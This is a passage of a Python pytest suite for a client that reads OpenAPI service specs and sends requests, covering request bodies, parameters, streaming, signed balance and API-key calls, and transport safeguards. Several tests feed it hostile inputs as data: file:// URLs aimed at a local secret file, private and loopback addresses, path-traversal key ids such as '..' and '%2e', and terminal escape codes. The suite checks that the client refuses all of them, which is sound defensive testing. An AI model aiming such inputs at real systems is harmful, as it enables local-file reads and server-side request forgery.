    value["paths"][path] = {method: operation}
    return value


def multipart_body(data: bytes, boundary: str) -> list[tuple[dict, bytes]]:
    """Each part of a multipart body as its headers and content."""
    parts = []
    for chunk in data.split(b"--" + boundary.encode())[1:-1]:
        head, _, content = chunk.strip(b"\r\n").partition(b"\r\n\r\n")
        headers = dict(line.split(": ", 1) for line in head.decode().split("\r\n"))
        parts.append((headers, content))
    return parts


class TestBodies:
    def test_a_multipart_body_sends_files_and_fields(self, web):
        upload = {
            "type": "object",
            "required": ["file", "model"],
            "properties": {
                "file": {"type": "string", "format": "binary"},
                "model": {"type": "string"},
                "options": {"type": "object"},
                "extra": {"type": "array", "items": {"type": "string", "format": "binary"}},
            },
        }
        web.pages[SPEC_URL] = with_operation(
            "/transcribe",
            "post",
            {
                "operationId": "transcribe",
                "requestBody": {
                    "required": True,
                    "content": {"multipart/form-data": {"schema": upload}},
                },
            },
        )
        op = load().operation("transcribe")
        assert [(i.name, i.binary) for i in op.inputs] == [
            ("file", True),
            ("model", False),
            ("options", False),
            ("extra", True),
        ]
        method, _, _, headers, data = op.prepare(
            {
                "file": ("talk.mp3", b"\x00\xffaudio"),
                "model": "m",
                "options": {"a": 1},
                "extra": [b"one", services.base64.b64encode(b"two").decode()],
            }
        )
        kind, _, boundary = headers["Content-Type"].partition("; boundary=")
        assert (method, kind) == ("POST", "multipart/form-data")
        parts = multipart_body(data, boundary)
        assert parts[0] == (
            {
                "Content-Disposition": 'form-data; name="file"; filename="talk.mp3"',
                "Content-Type": "audio/mpeg",
            },
            b"\x00\xffaudio",
        )
        assert parts[1] == ({"Content-Disposition": 'form-data; name="model"'}, b"m")
        assert parts[2][1] == b'{"a":1}' and parts[2][0]["Content-Type"] == "application/json"
        assert [content for _, content in parts[3:]] == [b"one", b"two"]
        with pytest.raises(ServiceError, match="as a file") as error:
            op.prepare({"file": "not base64!", "model": "m"})
        assert error.value.code == "invalid_argument"

    def test_a_file_input_may_be_nullable_or_a_reference(self, web):
        file = {"type": "string", "format": "binary"}
        ref = {"$ref": "#/components/schemas/File"}
        upload = {
            "type": "object",
            "properties": {
                "cover": {"anyOf": [file, {"type": "null"}], "title": "Cover"},
                "notes": {**ref, "description": "Notes"},
                "pages": {"oneOf": [{"type": "array", "items": ref}, {"type": "null"}]},
                "title": {"anyOf": [{"type": "string"}, {"type": "null"}]},
            },
        }
        body = {"content": {"multipart/form-data": {"schema": upload}}}
        api = with_operation("/books", "post", {"operationId": "addBook", "requestBody": body})
        api["components"]["schemas"]["File"] = file
        web.pages[SPEC_URL] = api
        op = load().operation("addBook")
        assert [(i.name, i.binary) for i in op.inputs] == [
            ("cover", True),
            ("notes", True),
            ("pages", True),
            ("title", False),
        ]
        inputs = {"cover": ("c.png", b"png"), "notes": b"n", "pages": [b"1", ("2.txt", b"2")]}
        _, _, _, headers, data = op.prepare(inputs)
        parts = multipart_body(data, headers["Content-Type"].partition("boundary=")[2])
        assert [head["Content-Disposition"] for head, _ in parts] == [
            'form-data; name="cover"; filename="c.png"',
            'form-data; name="notes"; filename="notes"',
            'form-data; name="pages"; filename="pages"',
            'form-data; name="pages"; filename="2.txt"',
        ]

    def test_a_form_body_is_urlencoded(self, web):
        form = {
            "type": "object",
            "properties": {
                "name": {"type": "string"},
                "tags": {"type": "array"},
                "meta": {"type": "object"},
            },
        }
        media = {"schema": form}
        web.pages[SPEC_URL] = with_operation(
            "/form",
            "post",
            {
                "operationId": "form",
                "requestBody": {"content": {"application/x-www-form-urlencoded": media}},
            },
        )
        headers, data = (
            load()
            .operation("form")
            .prepare({"name": "a b", "tags": ["x", "y"], "meta": {"k": "v"}})[3:]
        )
        assert headers["Content-Type"] == "application/x-www-form-urlencoded"
        assert data == b"name=a%20b&tags=x&tags=y&meta=%7B%22k%22%3A%22v%22%7D"
        media["encoding"] = {"meta": {"style": "deepObject"}}
        with pytest.raises(ServiceError, match="encodes its body's fields in a way clients"):
            load().operation("form")

    @pytest.mark.parametrize(
        "media,value,sent",
        [
            ("application/octet-stream", b"\x00\x01", b"\x00\x01"),
            ("image/*", ("photo.png", b"png"), b"png"),
            ("text/plain", "hello", b"hello"),
            ("application/xml", "<a/>", b"<a/>"),
            ("*/*", b"any", b"any"),
        ],
    )
    def test_a_body_that_is_not_json_is_sent_as_it_is(self, web, media, value, sent):
        web.pages[SPEC_URL] = with_operation(
            "/raw",
            "put",
            {
                "operationId": "raw",
                "requestBody": {"required": True, "content": {media: {}}},
            },
        )
        op = load().operation("raw")
        headers, data = op.prepare(body=value)[3:]
        assert data == sent
        assert headers["Content-Type"] == (
            media if "*" not in media else "application/octet-stream"
        )
        assert op.prepare({"body": value})[4] == sent

    def test_json_is_chosen_over_other_media_types(self, web):
        web.pages[SPEC_URL] = with_operation(
            "/both",
            "post",
            {
                "operationId": "either",
                "requestBody": {
                    "content": {
                        "multipart/form-data": {"schema": {"type": "object"}},
                        "application/json": {"schema": {"type": "object"}},
                    }
                },
            },
        )
        op = load().operation("either")
        assert (op.body_kind, op.body_type) == ("json", "application/json")


class TestParameters:
    def operation(self, web, parameters, path="/p/{id}"):
        web.pages[SPEC_URL] = with_operation(
            path, "get", {"operationId": "p", "security": [], "parameters": parameters}
        )
        return load().operation("p")

    @pytest.mark.parametrize(
        "style,explode,value,sent",
        [
            ("simple", False, ["a", "b"], "/p/a,b"),
            ("simple", True, {"x": 1, "y": 2}, "/p/x=1,y=2"),
            ("simple", False, {"x": 1, "y": 2}, "/p/x,1,y,2"),
        ],
    )
    def test_a_path_parameter_follows_its_style(self, web, style, explode, value, sent):
        param = {"name": "id", "in": "path", "style": style, "explode": explode}
        url = self.operation(web, [param]).prepare({"id": value})[1]
        assert urllib.parse.urlsplit(url).path == "/api/v1" + sent

    @pytest.mark.parametrize(
        "param,value,query",
        [
            ({"style": "form", "explode": False}, {"a": 1, "b": 2}, "q=a,1,b,2"),
            (
                {"schema": {"type": "array", "items": {"type": "object"}}},
                [{"a": 1}],
                "q=%7B%22a%22%3A1%7D",
            ),
        ],
    )
    def test_a_query_parameter_follows_its_style(self, web, param, value, query):
        op = self.operation(web, [{"name": "q", "in": "query", **param}], path="/p")
        assert urllib.parse.urlsplit(op.prepare({"q": value})[1]).query == query

    @pytest.mark.parametrize(
        "param",
        [
            {"name": "id", "in": "path", "style": "label"},
            {"name": "q", "in": "query", "style": "deepObject"},
            {"name": "q", "in": "query", "content": {"application/json": {}}},
            {"name": "s", "in": "cookie"},
        ],
        ids=["label", "deep-object", "content", "cookie"],
    )
    def test_only_a_required_parameter_clients_do_not_send_leaves_its_operation_out(
        self, web, param
    ):
        reason = f"takes the {param['in']} parameter '{param['name']}' in a way clients do not"
        with pytest.raises(ServiceError, match=reason):
            self.operation(web, [param | {"required": True}])
        if param["in"] != "path":  # which is always required
            assert [i.name for i in self.operation(web, [param]).inputs] == ["id"]

    def test_headers_openapi_ignores_never_hold_an_operation_back(self, web):
        op = self.operation(
            web,
            [
                {"name": "Content-Type", "in": "header", "required": True},
                {"name": "Authorization", "in": "header", "required": True},
                {"name": "Accept", "in": "header"},
                {"name": "X-Meta", "in": "header", "explode": True, "schema": {"type": "object"}},
            ],
            path="/p",
        )
        assert [i.name for i in op.inputs] == ["X-Meta"]
        assert op.prepare({"X-Meta": {"a": 1, "b": 2}})[3]["X-Meta"] == "a=1,b=2"

    @pytest.mark.parametrize(
        "parameters,name",
        [
            ([{"name": "id", "in": "query"}], "id"),
            (
                [{"name": "maxResults", "in": "query"}, {"name": "MaxResults", "in": "query"}],
                "max-results",
            ),
            ([{"name": "a b", "in": "query"}, {"name": "a-b", "in": "query"}], "a-b"),
        ],
    )
    def test_an_operation_whose_inputs_share_a_name_is_not_offered(self, web, parameters, name):
        with pytest.raises(ServiceError, match=f"has two inputs that go by '{name}'"):
            self.operation(web, [*parameters, {"name": "id", "in": "path"}])

    def test_a_parameter_without_a_command_name_is_sent_by_its_own(self, web):
        op = self.operation(web, [{"name": "id", "in": "path"}, {"name": "$", "in": "query"}])
        assert [(i.name, i.command) for i in op.inputs] == [("id", "id"), ("$", "")]
        assert op.prepare({"id": "p", "$": "d"})[1].endswith("/p/p?%24=d")
        with pytest.raises(ServiceError, match=r"has no input '\?'"):
            op.prepare({"id": "p", "?": "d"})

    def test_a_path_with_a_fragment_or_its_own_query_is_not_offered(self, web):
        value = spec()
        value["paths"]["/#X-Amz-Target=Service.List"] = {"post": {"operationId": "list"}}
        value["paths"]["/?Action=Describe"] = {"get": {"operationId": "describe"}}
        web.pages[SPEC_URL] = value
        reasons = {s.id: s.reason for s in load().skipped if s.id in ("list", "describe")}
        assert reasons == dict.fromkeys(
            ["list", "describe"], "has a path that does not start with / or holds ? or #"
        )

    def test_a_reference_may_be_percent_encoded(self, web):
        value = spec()
        value["paths"]["/jobs/{id}"]["get"]["parameters"].append(
            {"$ref": "#/paths/~1jobs~1%7Bid%7D/get/parameters/1"}
        )
        value["paths"]["/jobs/{id}"]["get"]["parameters"][1] = {"name": "X-Trace", "in": "header"}
        web.pages[SPEC_URL] = value
        assert [i.name for i in load().operation("getJob").inputs] == ["id", "X-Trace"]

    def test_a_spec_split_over_files_skips_what_it_cannot_read(self, web):
        split = spec()
        split["paths"]["/elsewhere"] = {"$ref": "paths.yaml#/elsewhere"}
        split["paths"]["/jobs"]["post"]["requestBody"] = {"$ref": "bodies.yaml#/Job"}
        # Whether the items are files decides how they are sent.
        files = {"type": "array", "items": {"$ref": "types.yaml#/File"}}
        upload = {"schema": {"type": "object", "properties": {"files": files}}}
        split["paths"]["/upload"] = {
            "post": {"requestBody": {"content": {"multipart/form-data": upload}}}
        }
        web.pages[SPEC_URL] = split
        service = load()
        assert "createJob" not in service.operations
        reasons = {s.path: s.reason for s in service.skipped}
        assert all(
            "in another file" in reasons[path] for path in ("/elsewhere", "/jobs", "/upload")
        )

    def test_a_tool_takes_what_a_request_sends(self, web):
        typed = spec(openapi="3.0.3")
        typed["components"]["schemas"]["Job"]["properties"] |= {
            "id": {"type": "string", "readOnly": True},
            "name": {"type": "string", "nullable": True},
            "size": {"enum": ["s", "m"], "nullable": True},
            "owner": {
                "type": "object",
                "required": ["name", ["not", "a", "name"], "id"],
                "properties": {"id": {"type": "string", "readOnly": True}, "name": {}},
            },
            "run": {
                "type": "object",
                "properties": {"id": {"$ref": "#/components/schemas/Id", "readOnly": True}},
            },
        }
        typed["components"]["schemas"]["Id"] = {"type": "string"}
        typed["components"]["schemas"]["Job"]["required"] = ["model", "id"]
        web.pages[SPEC_URL] = typed
        job = load().tool("createJob")["input_schema"]
        assert "id" not in job["properties"] and job["required"] == ["model"]
        owner = job["properties"]["owner"]
        assert list(owner["properties"]) == ["name"]
        assert owner["required"] == ["name", ["not", "a", "name"]]
        assert job["properties"]["run"]["properties"] == {}
        assert job["properties"]["name"]["type"] == ["string", "null"]
        assert job["properties"]["size"] == {
            "anyOf": [{"enum": ["s", "m", None]}, {"type": "null"}]
        }

    def test_discover_says_a_service_with_no_operation_cannot_be_used(self, web):
        web.pages[SPEC_URL] = spec(paths={})
        client = Client("finney", substrate=every_service({ALICE_HOT: DOC_URL}))
        found = asyncio.run(services.discover(client))
        assert found[0].service is not None and found[0].problem.startswith("offers no operation")

    def test_a_server_variable_without_a_default_takes_its_first_choice(self, web):
        server = {"url": "https://{region}.svc.example", "variables": {"region": {"enum": ["us"]}}}
        web.pages[SPEC_URL] = spec(servers=[server])
        assert load().operations["listModels"].api_url == "https://us.svc.example"


class TestStreaming:
    def test_a_streamed_body_is_not_cut_off_while_it_keeps_arriving(self):
        head = b"HTTP/1.0 200 OK\r\ncontent-type: text/event-stream\r\n\r\n"
        sink = io.BytesIO()
        with serving(head, b"data: x\n\n") as url:
            response = services._send(
                "GET", url, {}, b"", True, 1 << 20, 0.5, into=lambda head: sink
            )
        assert response.content == b"" and sink.getvalue() == b"data: x\n\n" * 30
        # Read whole, it has the time any response has.
        with serving(head, b"data: x\n\n") as url, pytest.raises(ServiceError) as error:
            services._send("GET", url, {}, b"", True, 1 << 20, 0.5, into=lambda head: None)
        assert error.value.code == "timeout"

    def test_a_failed_response_is_never_streamed(self, web):
        web.pages["https://svc.example/api/v1/models"] = Response(500, {}, b"broken")
        calls = []
        response = asyncio.run(
            load().call("listModels", into=lambda head: calls.append(head) or io.BytesIO())
        )
        assert (response.status, response.content, calls) == (500, b"broken", [])

    def test_every_byte_reaches_a_sink_that_takes_some_at_a_time(self):
        class Partial(io.BytesIO):
            def write(self, data):
                return super().write(data[:2])

        sink = Partial()
        services._stream(io.BytesIO(b"abcdef"), sink, "https://x.example", {"content-length": "6"})
        assert sink.getvalue() == b"abcdef"

    def test_a_sink_that_cannot_write_is_an_output_error(self):
        class Full(io.BytesIO):
            def write(self, data):
                raise OSError(28, "No space left on device")

        with pytest.raises(ServiceError, match="No space left") as error:
            services._stream(io.BytesIO(b"abc"), Full(), "https://x.example", {})
        assert error.value.code == "output"

    @pytest.mark.parametrize("fails", ["write", "flush"])
    def test_a_body_its_output_did_not_take_is_an_error(self, fails):
        class Full(io.BytesIO):
            def write(self, data):
                return 0 if fails == "write" else super().write(data)

            def flush(self):
                if fails == "flush":
                    raise OSError("disk full")

        sink = Full()
        head = b"HTTP/1.1 200 OK\r\nContent-Length: 3\r\n\r\nabc"
        with serving(head, b"") as url, pytest.raises(ServiceError) as error:
            services._send("GET", url, {}, b"", True, 1 << 20, 2, into=lambda head: sink)
        assert error.value.code == "output"

    def test_an_output_that_cannot_be_opened_is_an_output_error(self):
        def into(head):
            raise OSError(28, "No space left on device")

        head = b"HTTP/1.1 200 OK\r\nContent-Length: 3\r\n\r\nabc"
        with serving(head, b"") as url, pytest.raises(ServiceError) as error:
            services._send("GET", url, {}, b"", True, 1 << 20, 2, into=into)
        assert str(error.value).startswith(f"cannot write the response from {url}: ")
        assert (error.value.code, error.value.status) == ("output", 200)


class TestBalance:
    def test_an_unsigned_read_names_the_hotkey(self, web):
        service = load()
        web.pages[f"{BALANCE_URL}?hotkey={BOB_HOT}"] = {"balance_usd": "1.00"}
        assert asyncio.run(service.balance(BOB_HOT)) == {"balance_usd": "1.00"}
        assert http_auth.HEADER_SIGNATURE not in web.sent[-1][2]

    def test_a_signed_read_is_the_signers_and_keeps_the_query(self, web, key):
        web.pages[DOC_URL] = document(
            payments=[{"type": "gamma", "signature": "btauth/1", "balance": f"{BALANCE_URL}?v=2"}]
        )
        service = load()
        web.pages[f"{BALANCE_URL}?v=2&hotkey={key.ss58_address}"] = signed_only(
            {"remaining_usd": "0"}
        )
        assert asyncio.run(service.balance(signer=key)) == {"remaining_usd": "0"}
        assert http_auth.HEADER_SIGNATURE not in web.sent[-2][2]  # asked unsigned first
        assert caller(web.sent[-1], service).hotkey_ss58 == key.ss58_address

    def test_balance_url_uses_only_the_requested_hotkey(self, web):
        web.pages[DOC_URL] = document(
            payments=[
                {
                    "type": "gamma",
                    "signature": "btauth/1",
                    "balance": f"{BALANCE_URL}?hotkey={ALICE_HOT}&version=",
                }
            ]
        )
        expected = f"{BALANCE_URL}?version=&hotkey={BOB_HOT}"
        web.pages[expected] = {"hotkey": BOB_HOT, "remaining_usd": "0"}
        assert asyncio.run(load().balance(BOB_HOT))["hotkey"] == BOB_HOT
        assert web.sent[-1][1] == expected

    def test_a_balance_for_another_hotkey_is_refused(self, web):
        service = load()
        web.pages[f"{BALANCE_URL}?hotkey={BOB_HOT}"] = {"hotkey": ALICE_HOT, "remaining_usd": "9"}
        with pytest.raises(ServiceError, match=r"is .*'s, not"):
            asyncio.run(service.balance(BOB_HOT))


class TestKeys:
    def test_signed_lifecycle_uses_the_document_without_reading_openapi(self, web):
        web.pages[DOC_URL]["payments"][0]["keys"] = "/gamma/keys/"
        web.pages[SPEC_URL] = None
        with pytest.raises(ServiceError, match="OpenAPI"):
            load()
        web.sent.clear()
        client = Client("finney", substrate=chain({ALICE_HOT: DOC_URL}))
        service = asyncio.run(services.load_document(client, 1))
        keys = service.keys
        signer = Keypair.create_from_uri("//Bob//hot")
        created = Response(201, {}, json.dumps(ISSUED_KEY).encode())
        listed = {k: v for k, v in ISSUED_KEY.items() if k != "api_key"}
        listed["created_at"] = "2026-12-03T00:00:00Z"
        web.pages[KEYS_URL + "/"] = created
        web.pages[KEYS_URL + "/key.1"] = Response(204, {}, b"")
        assert asyncio.run(keys.create(signer=signer, name="ci")) == ISSUED_KEY
        web.pages[KEYS_URL + "/"] = {"keys": [listed]}
        assert asyncio.run(keys.list(signer=signer)) == {"keys": [listed]}
        assert asyncio.run(keys.revoke("key.1", signer=signer)) is None
        assert [(method, url, data) for method, url, _, data in web.sent] == [
            ("GET", DOC_URL, b""),
            ("POST", KEYS_URL + "/", b'{"name":"ci"}'),
            ("GET", KEYS_URL + "/", b""),
            ("DELETE", KEYS_URL + "/key.1", b""),
        ]
        assert all(
            caller(sent, service).hotkey_ss58 == signer.ss58_address for sent in web.sent[1:]
        )
        assert all("Authorization" not in headers for _, _, headers, _ in web.sent)
        assert all(
            headers["Cache-Control"] == "no-cache, no-store" for _, _, headers, _ in web.sent[1:]
        )
        for key_id in ("..", "a/b", "%2e", "a#b"):
            with pytest.raises(ServiceError, match="invalid API key id"):
                asyncio.run(keys.revoke(key_id, signer=signer))
        assert len(web.sent) == 4

    def test_key_discovery_is_optional_and_only_published_urls_may_sign(self, web, key):
        service = load()
        assert dict(inspect.getmembers(service))["keys"]
        with pytest.raises(ServiceError, match="does not offer API keys"):
            asyncio.run(service.keys.list(signer=key))
        web.pages[DOC_URL]["payments"][0]["keys"] = "http://127.0.0.1/keys"
        service = load()
        with pytest.raises(ServiceError, match="public host"):
            asyncio.run(service.keys.list(signer=key))
        web.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        service = asyncio.run(services.load_url(DOC_URL))
        with pytest.raises(ServiceError, match="read by its url"):
            asyncio.run(service.keys.list(signer=key))
        assert not [url for _, url, _, _ in web.sent if url == KEYS_URL]

    @pytest.mark.parametrize("status", [200, 307, 402, 409])
    def test_key_errors_keep_response_bodies_out_of_diagnostics(self, web, status):
        web.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        web.pages[KEYS_URL] = Response(
            status, {"content-type": "application/json"}, b'{"error":"private-token"}'
        )
        with pytest.raises(ServiceError, match=f"HTTP {status}") as error:
            asyncio.run(load().keys.create(signer=Keypair.create_from_uri("//Bob//hot")))
        assert error.value.status == status
        assert "private-token" not in str(error.value)
        if status == 200:
            assert "(expected 201). List your API keys" in str(error.value)

    def test_key_list_returns_only_metadata_and_rejects_duplicate_ids(self, web, key):
        web.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        keys = load().keys
        row = {
            "key_id": "k1",
            "name": None,
            "created_at": "2026-12-03T00:00:00Z",
            "expires_at": None,
        }
        listed = {**row, "extension": {"credential": "test-only"}}
        web.pages[KEYS_URL] = {"keys": [listed], "internal": {"metadata": "test-only"}}
        assert asyncio.run(keys.list(signer=key)) == {"keys": [row]}
        for invalid in ([listed, row], [{**row, "created_at": None}]):
            web.pages[KEYS_URL] = {"keys": invalid}
            with pytest.raises(ServiceError, match="invalid API key list"):
                asyncio.run(keys.list(signer=key))

    def test_key_create_validates_metadata_before_signing(self, web, key):
        web.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        keys = load().keys
        for kwargs in (
            {"name": 8},
            {"name": "\ud800"},
            {"expires_at": "tomorrow"},
            {"expires_at": "2000-01-01T00:00:00Z"},
        ):
            with pytest.raises(ServiceError) as error:
                asyncio.run(keys.create(signer=key, **kwargs))
            assert error.value.code == "invalid_argument"
        assert not [url for _, url, _, _ in web.sent if url == KEYS_URL]

    def test_key_create_redacts_transport_details_and_gives_recovery(self, web, key, monkeypatch):
        web.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        keys = load().keys

        def incomplete(*args, **kwargs):
            raise ServiceError("transport detail", code="unreachable")

        monkeypatch.setattr(services, "_send", incomplete)
        with pytest.raises(ServiceError, match="List your API keys before retrying") as error:
            asyncio.run(keys.create(signer=key))
        assert error.value.code == "unreachable"
        assert "transport detail" not in str(error.value)

    def test_key_create_rejects_a_non_bearer_token(self, web, key):
        web.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        value = {**ISSUED_KEY, "api_key": "example:token"}
        web.pages[KEYS_URL] = Response(201, {}, json.dumps(value).encode())
        with pytest.raises(ServiceError, match="invalid API key record") as error:
            asyncio.run(load().keys.create(signer=key))
        assert value["api_key"] not in str(error.value)

    def test_gateway_needs_complete_specs_and_an_explicit_bearer_alternative(self, web):
        web.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        alternate = "https://svc.example/other.json"
        web.pages[DOC_URL]["services"].append({"type": "openapi", "endpoint": alternate})
        primary = web.pages[SPEC_URL]
        primary["servers"] = [{"url": "https://INFERENCE.example:443"}]
        path = "/tenant/v1/messages"
        primary["paths"][path] = {"post": {"security": [{"btauth": []}, {"key": []}]}}
        service = load()
        assert service.operation(f"POST {path}").auth == "hotkey"
        with pytest.raises(ServiceError, match="could not read all"):
            service._gateway_url("claude-code")

        web.pages[alternate] = spec(
            servers=[{"url": "https://inference.example/tenant/v1"}],
            paths={"/messages": {"post": {"security": [{"key": []}]}}},
        )
        assert load()._gateway_url("claude-code") == "https://inference.example/tenant"
        primary["paths"][path]["post"]["security"] = None
        primary["security"] = [{"key": []}]
        web.pages[alternate]["servers"][0]["url"] = "https://another.example/tenant/v1"
        assert load()._gateway_url("claude-code") == "https://another.example/tenant"
        web.pages[alternate]["paths"]["/messages"]["post"]["security"] = [{"key": None}]
        with pytest.raises(ServiceError, match="no bearer base URL"):
            load()._gateway_url("claude-code")


class TestTransport:
    def request(self, signed: bool) -> urllib.request.Request:
        headers = {http_auth.HEADER_SIGNATURE: "0x00"} if signed else {}
        return urllib.request.Request("https://svc.example/a", headers=headers)

    def test_a_signed_request_is_never_redirected(self):
        handler = services._Redirects(False)
        assert (
            handler.redirect_request(self.request(True), None, 307, "", {}, "https://svc.example/b")
            is None
        )

    def test_a_request_with_a_body_is_never_redirected(self):
        posted = urllib.request.Request("https://svc.example/a", data=b"{}", method="POST")
        handler = services._Redirects(False)
        assert handler.redirect_request(posted, None, 302, "", {}, "https://svc.example/b") is None

    def test_the_opener_fetches_only_http_and_https(self):
        # build_opener would also mount file://, ftp:// and data:, so a url that
        # slipped past the scheme check could read a local file. These must not open.
        secret = Path(tempfile.mkdtemp()) / "secret.txt"
        secret.write_text("SECRET")
        for url in (f"file://{secret}", "data:text/plain,inline", "ftp://ftp.example/x"):
            with pytest.raises(urllib.error.URLError, match="unknown url type"):
                services._opener(False).open(urllib.request.Request(url))

    def test_a_name_for_a_private_address_is_refused(self):
        with socket.create_server(("127.0.0.1", 0)) as server:
            port = server.getsockname()[1]
            for url in (f"https://localhost.:{port}/", f"https://127.1:{port}/"):
                with pytest.raises(ServiceError, match="is not a public host"):
                    services._send("GET", services._checked_url(url, "the API"), {}, b"")

    def test_localhost_is_only_this_machine(self, monkeypatch):
        elsewhere = [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("192.0.2.1", 9))]
        monkeypatch.setattr(services, "_lookup", lambda host, port, deadline: elsewhere)
        with pytest.raises(ServiceError, match="localhost is not this machine"):
            services._send("GET", "http://localhost:9/", {}, b"", True)

    def test_an_error_quotes_no_terminal_controls(self):
        assert str(ServiceError("no operation 'a\x1b[2Jb'")) == "no operation 'a[2Jb'"

    def test_an_unsigned_request_is_redirected_only_to_an_allowed_url(self):
        handler = services._Redirects(False)
        moved = handler.redirect_request(
            self.request(False), io.BytesIO(), 301, "", {}, "https://svc.example/b"
        )
        assert moved.full_url == "https://svc.example/b"
        with pytest.raises(ServiceError, match="must be https"):
            handler.redirect_request(self.request(False), None, 301, "", {}, "http://svc.example/b")
        for private in ("http://127.0.0.1:9944/", "https://localhost/", "https://192.168.1.1/"):
            with pytest.raises(ServiceError, match="not a public host"):
                handler.redirect_request(self.request(False), None, 302, "", {}, private)

    def test_a_header_input_is_not_redirected_to_another_host(self):
        request = urllib.request.Request("https://svc.example/a", headers={"X-Api-Key": "k"})
        handler = services._Redirects(False)
        same = handler.redirect_request(request, io.BytesIO(), 302, "", {}, "https://svc.example/b")
        other = handler.redirect_request(
            request, io.BytesIO(), 302, "", {}, "https://elsewhere.example/b"
        )
        assert same.get_header("X-api-key") == "k" and other.get_header("X-api-key") is None

    def test_a_redirect_is_followed_without_reading_its_body(self):
        class Body(io.BytesIO):
            def read(self, *args):
                assert self.closed, "the body was read"
                return b""

        class Opener:
            def open(self, request, timeout):
                return request.full_url

        handler = services._Redirects(False)
        handler.parent = Opener()
        request = self.request(False)
        request.timeout = 1
        body = Body(b"x" * 1024)
        location = {"location": "https://svc.example/b"}
        assert handler.http_error_302(request, body, 302, "", location) == location["location"]
        assert body.closed

    def test_too_many_redirects_are_refused(self):
        handler = services._Redirects(False)
        location = {"location": "https://svc.example/b"}
        for visited in (
            {location["location"]: handler.max_repeats},
            {f"https://svc.example/{i}": 1 for i in range(handler.max_redirections)},
        ):
            hop = handler.redirect_request(
                self.request(False), io.BytesIO(), 302, "", {}, "https://svc.example/hop"
            )
            hop.redirect_dict = visited
            with pytest.raises(ServiceError) as error:
                handler.http_error_302(hop, io.BytesIO(), 302, "", location)
            assert str(error.value) == "https://svc.example/a redirects too many times"

    def test_the_deadline_shuts_a_socket_that_tls_has_taken_over(self):
        ours, theirs = socket.socketpair()
        with services._Deadline(30) as deadline:
            deadline.watch(ours)
            taken = socket.socket(fileno=ours.detach())  # as wrapping it in TLS does
            deadline.shut()
            assert theirs.recv(1) == b""
            taken.close()
        theirs.close()

    @pytest.mark.parametrize(
        "address",
        [
            "64:ff9b::a00:1",
            "::ffff:10.0.0.1",
            "::ffff:127.0.0.1",
            "::ffff:0:127.0.0.1",
            "::127.0.0.1",
            "10.0.0.1",
            "fec0::1",
        ],
    )
    def test_an_address_that_stands_for_a_private_one_is_private(self, address):
        assert not services._is_global(address)
        assert services._is_global("64:ff9b::808:808") and services._is_global("8.8.8.8")

    def test_public_services_connect_directly(self, monkeypatch):
        monkeypatch.setenv("https_proxy", "http://proxy.example")
        services._opener.cache_clear()
        opener = services._opener(False)
        assert not any(isinstance(h, urllib.request.ProxyHandler) for h in opener.handlers)

    def test_exhausted_dns_capacity_obeys_the_request_deadline(self, monkeypatch):
        monkeypatch.setattr(services, "_resolver_slots", threading.Semaphore(0))
        with services._Deadline(0.05) as deadline, pytest.raises(TimeoutError):
            services._lookup("unresolved.example", 443, deadline)

    @pytest.mark.parametrize("seconds", [0, -1, float("nan"), float("inf"), 10**300, True])
    def test_invalid_deadlines_never_start_a_request(self, seconds):
        with pytest.raises(ServiceError) as error:
            services._send("GET", "https://svc.example", {}, b"", timeout=seconds)
        assert error.value.code == "invalid_argument"

    def test_no_time_to_connect_is_a_timeout(self):
        with (
            socket.create_server(("127.0.0.1", 0)) as server,
            pytest.raises(ServiceError, match="did not answer within") as error,
        ):
            port = server.getsockname()[1]
            services._send("GET", f"http://127.0.0.1:{port}/", {}, b"", True, 1 << 20, 1e-9)
        assert error.value.code == "timeout"

    def test_a_host_that_trickles_is_cut_off_at_the_deadline(self):
        with socket.create_server(("127.0.0.1", 0)) as server:
            port = server.getsockname()[1]

            def trickle():
                conn, _ = server.accept()
                conn.recv(1024)
                conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 100\r\n\r\n")
                for _ in range(30):
                    time.sleep(0.1)
                    with contextlib.suppress(OSError):
                        conn.sendall(b"x")
                conn.close()

            thread = threading.Thread(target=trickle, daemon=True)
            thread.start()
            started = time.monotonic()
            with pytest.raises(ServiceError, match=r"did not answer within 0\.5 s"):
                services._send("GET", f"http://127.0.0.1:{port}/", {}, b"", True, 1 << 20, 0.5)
            assert time.monotonic() - started < 2

    @pytest.mark.parametrize(
        "head,body",
        [
            (b"HTTP/1.0 200 OK\r\ncontent-type: application/json\r\n\r\n", b"1,"),
            (b"HTTP/1.0 200 OK\r\n", b"X-A: b\r\n"),
        ],
        ids=["until-close", "headers"],
    )
    def test_a_response_cut_off_at_the_deadline_is_not_a_success(self, head, body):
        with (
            serving(head, body) as url,
            pytest.raises(ServiceError, match=r"did not answer within 0\.5 s"),
        ):
            services._send("GET", url, {}, b"", True, 1 << 20, 0.5)

    def test_a_slow_name_lookup_counts_against_the_deadline(self, monkeypatch):
        def slow(*args, **kwargs):
            time.sleep(3)
            return []

        monkeypatch.setattr(services.socket, "getaddrinfo", slow)
        started = time.monotonic()
        with pytest.raises(ServiceError, match=r"did not answer within 0\.5 s"):
            services._send("GET", "http://slow.example/", {}, b"", True, 1 << 20, 0.5)
        assert time.monotonic() - started < 2

    def test_a_cancelled_call_stops_its_request(self):
        async def cancelled(url):
            with contextlib.suppress(asyncio.TimeoutError):
                await asyncio.wait_for(
                    services._threaded(services._send, "GET", url, {}, b"", True, 1 << 20, 30), 0.3
                )

        with serving(b"HTTP/1.0 200 OK\r\n\r\n", b"x") as url:
            started = time.monotonic()
            asyncio.run(cancelled(url))  # waits for the request's thread
            assert time.monotonic() - started < 2

    @pytest.mark.parametrize("body", [b"", b"abc"])
    def test_a_response_that_ends_early_is_refused(self, body):
        class Reply:
            def read(self, limit):
                return body

        with pytest.raises(ServiceError, match="ended early"):
            services._read(Reply(), 1 << 20, "https://svc.example", {"content-length": "10"})

    @pytest.mark.parametrize(
        "length,code",
        [("-1", "unusable"), ("10,100", "unusable"), ("9" * 6000, "limit_exceeded")],
    )
    def test_malformed_or_oversized_lengths_fail_before_reading(self, length, code):
        with pytest.raises(ServiceError) as error:
            services._read(None, 1024, "https://svc.example", {"content-length": length})
        assert error.value.code == code

    def test_a_response_over_the_limit_is_refused(self):
        class Reply:
